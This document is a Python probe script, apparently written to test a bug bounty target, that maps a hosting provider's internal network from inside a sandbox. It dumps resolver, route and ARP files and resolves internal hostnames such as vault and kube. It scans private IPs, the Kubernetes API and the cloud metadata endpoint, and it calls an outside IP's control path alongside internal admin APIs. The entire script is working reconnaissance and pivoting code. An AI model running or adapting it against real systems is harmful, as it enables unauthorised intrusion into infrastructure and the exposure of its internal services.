import socket,sys,time,urllib.request,os
print("== RTPROBE-VJ7 start",time.strftime("%Y-%m-%d %H:%M:%S",time.gmtime()),flush=True)
print("HOST=%s UID=%s"%(socket.gethostname(),os.getuid()),flush=True)
for f in ("/etc/resolv.conf","/proc/net/route","/proc/net/arp"):
    try: print("--",f,"\n"+open(f).read()[:600],flush=True)
    except Exception as e: print("--",f,"ERR",e,flush=True)
names=["harbor.timeweb.net","gitlab.timeweb.net","directus-twtech.timeweb.net","vault.timeweb.net","kube.timeweb.net","repo.timeweb.net"]
print("-- dns",flush=True)
for n in names:
    try: print(" %-32s %s"%(n,socket.gethostbyname(n)),flush=True)
    except Exception as e: print(" %-32s ERR %s"%(n,e),flush=True)
tg=[("192.168.4.72",8000),("192.168.3.152",80),("192.168.1.98",80),("192.168.1.98",443),
    ("192.168.4.2",443),("192.168.0.153",8200),("192.168.2.19",80),("192.168.3.98",80),
    ("10.96.0.1",443),("169.254.169.254",80),("172.18.0.1",80),("2.26.122.64",3000)]
print("-- tcp",flush=True)
for h,p in tg:
    t0=time.time(); s=socket.socket(); s.settimeout(4)
    try:
        s.connect((h,p)); print(" %-22s OPEN %.2fs"%("%s:%d"%(h,p),time.time()-t0),flush=True)
    except Exception as e:
        print(" %-22s %s %.2fs"%("%s:%d"%(h,p),type(e).__name__+":"+str(e),time.time()-t0),flush=True)
    finally:
        try: s.close()
        except Exception: pass
print("-- http with headers",flush=True)
for u in ["http://2.26.122.64:3000/vj7ctl","http://192.168.3.152/server/health","http://192.168.1.98/api/v2.0/systeminfo"]:
    t0=time.time()
    try:
        r=urllib.request.urlopen(urllib.request.Request(u,headers={"X-Bug-Bounty":"Beltas","Authorization":"Bearer probe"}),timeout=6)
        print(" %-50s %s %.2fs %s"%(u,r.status,time.time()-t0,r.read(120)),flush=True)
    except Exception as e:
        print(" %-50s ERR %s %.2fs"%(u,e,time.time()-t0),flush=True)
print("== RTPROBE-VJ7 done",flush=True)
